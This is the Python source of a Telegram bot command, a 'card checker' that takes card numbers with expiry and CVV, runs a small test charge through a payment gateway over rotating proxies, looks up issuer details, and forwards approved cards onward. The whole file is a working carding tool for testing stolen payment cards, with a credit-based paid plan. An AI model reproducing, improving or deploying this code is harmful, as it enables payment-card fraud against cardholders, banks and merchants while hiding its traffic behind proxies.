import httpx
import time
import asyncio
from pyrogram import Client, filters
from FUNC.usersdb_func import *
from FUNC.defs import *
from TOOLS.check_all_func import *
from TOOLS.getbin import *
from .response import *
from .gate import *

async def get_proxy_format():
    return await asyncio.to_thread(_get_proxy_format)

def _get_proxy_format():
    import random
    getproxy = random.choice(open("FILES/proxy.txt", "r", encoding="utf-8").read().splitlines())
    proxy_ip = getproxy.split(":")[0]
    proxy_port = getproxy.split(":")[1]
    proxy_user = getproxy.split(":")[2]
    proxy_password = getproxy.split(":")[3]
    proxies = {
        "https://": f"http://{proxy_user}:{proxy_password}@{proxy_ip}:{proxy_port}",
        "http://": f"http://{proxy_user}:{proxy_password}@{proxy_ip}:{proxy_port}",
    }
    return proxies

async def check_proxy_status(proxies):
    try:
        async with httpx.AsyncClient(proxies=proxies) as client:
            response = await client.get("http://httpbin.org/ip", timeout=5)
            return response.status_code == 200
    except:
        return False

@Client.on_message(filters.command("chk2", [".", "/"]))
async def stripe_auth_cmd(Client, message):
    try:
        user_id = str(message.from_user.id)
        plan = await get_user_plan(message.from_user.id)
        plan_display = "Free User" if plan == "Free" else f"Premium User ({plan})"

        checkall = await check_all_thing(Client, message)

        gateway = "sitebase [1$]"

        if checkall[0] == False:
            return

        role = checkall[1]
        getcc = await getmessage(message)
        if getcc == False:
            resp = f"""
<b>Result:</b> - <b>Invalid Input</b>
<b>Card:</b> Not Found
<b>Response:</b> No CC Found in your input
<b>Gate:</b> {gateway}
<b>Plan:</b> {plan_display}
<b>Bot by:</b> @omuteche
"""
            await message.reply_text(resp)
            return

        cc, mes, ano, cvv = getcc[0], getcc[1], getcc[2], getcc[3]
        fullcc = f"{cc}|{mes}|{ano}|{cvv}"

        firstresp = f"""
↯ Checking.

- Card - <code>{fullcc}</code> 
- Gateway -  <i>{gateway}</i>
- Response - Checking...
"""
        await asyncio.sleep(0.5)
        firstchk = await message.reply_text(firstresp, message.id)

        secondresp = f"""
↯ Checking..

- Card - <code>{fullcc}</code> 
- Gateway -  <i>{gateway}</i>
- Response - Processing...
"""
        await asyncio.sleep(0.5)
        secondchk = await Client.edit_message_text(message.chat.id, firstchk.id, secondresp)

        start = time.perf_counter()
        proxies = await get_proxy_format()
        session = httpx.AsyncClient(
            timeout=30, proxies=proxies, follow_redirects=True)
        sks = await getallsk()
        result = await create_cvv_charge(fullcc, session)
        getbin = await get_bin_details(cc)
        getresp = await get_charge_resp(result, user_id, fullcc)
        status = getresp["status"]
        response = getresp["response"]

        thirdresp = f"""
↯ Checking...

- Card - <code>{fullcc}</code> 
- Gateway -  <i>{gateway}</i>
- Response - {response}
"""
        await asyncio.sleep(0.5)
        thirdcheck = await Client.edit_message_text(message.chat.id, secondchk.id, thirdresp)

        brand = getbin[0]
        type = getbin[1]
        level = getbin[2]
        bank = getbin[3]
        country = getbin[4]
        flag = getbin[5]
        currency = getbin[6]

        proxy_status = "Proxy Live" if await check_proxy_status(proxies) else "Proxy Dead"

        finalresp = f"""
{status}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Card: <code>{fullcc}</code> 
Gateway: <i>{gateway}</i>
Response: {response}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Info: {brand} - {type} - {level}
Bank: {bank} 
Country: {country} - {flag} - {currency}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Proxy: {proxy_status}
Time Spent: {time.perf_counter() - start:0.2f} seconds
Checked by: {message.from_user.first_name} [{role}]
"""
        await asyncio.sleep(0.5)
        await Client.edit_message_text(message.chat.id, thirdcheck.id, finalresp)
        await setantispamtime(user_id)
        await deductcredit(user_id)
        if status == "Approved" or status == "Approved":
            await sendcc(finalresp, session)
        await session.aclose()

    except Exception as e:
        import traceback
        await error_log(traceback.format_exc())

# Modern reply template function (example)
async def send_result(message, cc, status, response, gateway):
    emoji = "Approved" if status.lower() == "live" else "Declined" if status.lower() == "dead" else "Unknown"
    result_text = f"""
<b>Result:</b> {emoji}
<b>Card:</b> <code>{cc}</code>
<b>Response:</b> {response}
<b>Gateway:</b> {gateway}
<b>Bot by:</b> @omuteche
"""
    await message.reply_text(result_text.strip())

